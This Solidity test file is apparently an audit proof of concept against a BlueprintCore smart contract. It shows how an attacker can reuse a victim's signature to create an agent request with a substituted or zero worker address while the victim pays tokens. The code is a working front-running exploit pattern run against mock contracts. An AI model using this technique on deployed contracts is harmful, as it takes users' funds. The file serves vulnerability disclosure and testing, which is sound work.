// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../../src/BlueprintCore.sol";

contract Exploit_225_L03_r2 is ExhibitHarness {
    address private victim;
    address private attacker;
    address private attackerWorker;
    address private originalWorker;
    string private constant PROPOSAL = "proposal";
    string private constant SERVER = "app.crestal.network";

    function exploit() internal override {
        victim = vm.addr(0xA11CE);
        attacker = address(0xB0B);
        attackerWorker = address(0xBAD);
        originalWorker = workerAddress;

        _setup();
        _register();
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        _attackSubstituteWorker();
        _attackZeroWorker();
    }

    function _setup() private {
        mockToken.mint(victim, 1000 ether);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100 ether);
    }

    function _register() private {
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
    }

    function _attackSubstituteWorker() private {
        bytes32 pid = keccak256("project1");
        (bytes memory sig, ) = generateSignature(pid, PROPOSAL, SERVER);
        vm.prank(attacker);
        bytes32 req = blueprint.createAgentWithTokenWithSig(
            pid, PROPOSAL, attackerWorker, SERVER, address(mockToken), sig
        );
        (, address deployWorker) = blueprint.requestDeploymentStatus(req);
        assertEq(deployWorker, attackerWorker, "worker not substituted");
        assertLt(mockToken.balanceOf(victim), 1000 ether, "victim did not pay");
        vm.expectRevert();
        vm.prank(originalWorker);
        blueprint.submitDeploymentRequest(pid, req);
    }

    function _attackZeroWorker() private {
        bytes32 pid = keccak256("project2");
        (bytes memory sig, ) = generateSignature(pid, PROPOSAL, SERVER);
        vm.prank(attacker);
        bytes32 req = blueprint.createAgentWithTokenWithSig(
            pid, PROPOSAL, address(0), SERVER, address(mockToken), sig
        );
        (BlueprintCore.Status status, address deployWorker) = blueprint.requestDeploymentStatus(req);
        assertEq(deployWorker, address(0), "zero worker not set");
        assertEq(uint256(status), uint256(BlueprintCore.Status.Issued), "not public request");
    }
}

